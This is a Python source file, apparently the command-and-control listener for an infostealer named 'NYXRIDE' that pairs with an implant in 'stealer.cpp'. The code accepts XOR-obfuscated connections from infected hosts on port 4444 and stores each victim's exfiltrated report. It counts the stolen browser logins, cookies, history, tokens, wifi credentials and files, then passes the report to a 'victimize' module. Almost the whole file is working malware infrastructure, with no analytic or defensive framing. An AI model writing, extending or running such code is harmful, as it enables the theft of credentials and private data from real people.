#!/usr/bin/env python3
"""NYXRIDE listener paired with src/stealer.cpp.

Wire contract (mirrors cfg:: in stealer.cpp):
  4-byte big-endian length + payload XORed with WIRE_KEY, 16 MiB frame cap.
  implant -> server: "HELLO|<host>|<pid>"            (handshake)
  server -> implant: "ack"
  implant -> server: 1 flag byte (1 = more chunks, 0 = last) + up to 1 MiB of JSON
  server -> implant: "ack"
"""
import argparse, json, os, socket, struct, sys, threading, time

WIRE_KEY = bytes([0x5A,0xC3,0x19,0x7E,0x42,0x91,0x0D,0xB7,0x66,0xE0,0x2F,0x8B,0xD4,0x3C,0x71,0xA8])
MAX_FRAME = 16 * 1024 * 1024
MAX_REPORT = 256 * 1024 * 1024
DEFAULT_PORT = 4444


def xor_bytes(data: bytes) -> bytes:
    if not data:
        return data
    ks = (WIRE_KEY * (len(data) // len(WIRE_KEY) + 1))[:len(data)]
    return (int.from_bytes(data, "big") ^ int.from_bytes(ks, "big")).to_bytes(len(data), "big")


def recv_exact(sock, n):
    parts, got = [], 0
    while got < n:
        chunk = sock.recv(min(n - got, 1 << 20))
        if not chunk:
            return None
        parts.append(chunk)
        got += len(chunk)
    return b"".join(parts)


def send_frame(sock, payload: bytes) -> bool:
    body = xor_bytes(payload)
    try:
        sock.sendall(struct.pack(">I", len(body)) + body)
        return True
    except OSError:
        return False


def recv_frame(sock):
    hdr = recv_exact(sock, 4)
    if hdr is None:
        return None
    (n,) = struct.unpack(">I", hdr)
    if n == 0 or n > MAX_FRAME:
        return None
    body = recv_exact(sock, n)
    return None if body is None else xor_bytes(body)


def handle(sock, addr, out_dir):
    try:
        sock.settimeout(30.0)
        hello = recv_frame(sock)
        if not hello:
            return
        text = hello.decode("utf-8", "replace")
        if not text.startswith("HELLO|"):
            print(f"[-] {addr[0]}: bad handshake {text[:60]!r}")
            return
        send_frame(sock, b"ack")
        sock.settimeout(60.0)
        buf = bytearray()
        while True:
            frame = recv_frame(sock)
            if frame is None or len(frame) < 1:
                print(f"[-] {addr[0]}: stream ended mid-report")
                return
            buf += frame[1:]
            if len(buf) > MAX_REPORT:
                print(f"[-] {addr[0]}: report over cap, dropped")
                return
            if frame[0] == 0:
                break
        send_frame(sock, b"ack")
        raw = bytes(buf)
        stamp = time.strftime("%Y%m%d-%H%M%S")
        parts = text.split("|")
        name = f"report_{parts[1]}_{parts[2]}_{stamp}.json"
        os.makedirs(out_dir, exist_ok=True)
        path = os.path.join(out_dir, name)
        with open(path, "wb") as f:
            f.write(raw)
        summary = summarize(raw)
        print(f"[+] {addr[0]} {text}")
        print(f"    saved {path} ({len(raw)} bytes)")
        print("    " + summary)
        try:
            import victimize
            folder = victimize.render(path)
            print(f"    desktop folder: {folder}")
        except Exception as e:
            print(f"    victimize failed: {e}")
    except OSError as e:
        print(f"[-] {addr[0]}: {e}")
    finally:
        try:
            sock.close()
        except OSError:
            pass


def summarize(raw: bytes) -> str:
    try:
        d = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return "report stored as raw bytes (non-UTF-8 content inside)"
    br = d.get("browsers") or []
    logins = sum(len(b.get("logins") or []) for b in br)
    cookies = sum(len(b.get("cookies") or []) for b in br)
    hist = sum(len(b.get("history") or []) for b in br)
    return (f"browsers={len(br)} logins={logins} cookies={cookies} history={hist} "
            f"tokens={len(d.get('tokens') or [])} wifi={len(d.get('wifi') or [])} files={len(d.get('files') or [])}")


def main() -> int:
    ap = argparse.ArgumentParser(description="NYXRIDE report listener")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--out", default="reports")
    args = ap.parse_args()
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((args.host, args.port))
    srv.listen(32)
    print(f"[*] NYXRIDE listening on {args.host}:{args.port} -> {os.path.abspath(args.out)}")
    try:
        while True:
            sock, addr = srv.accept()
            threading.Thread(target=handle, args=(sock, addr, args.out), daemon=True).start()
    except KeyboardInterrupt:
        print("\n[*] shutting down")
    finally:
        srv.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
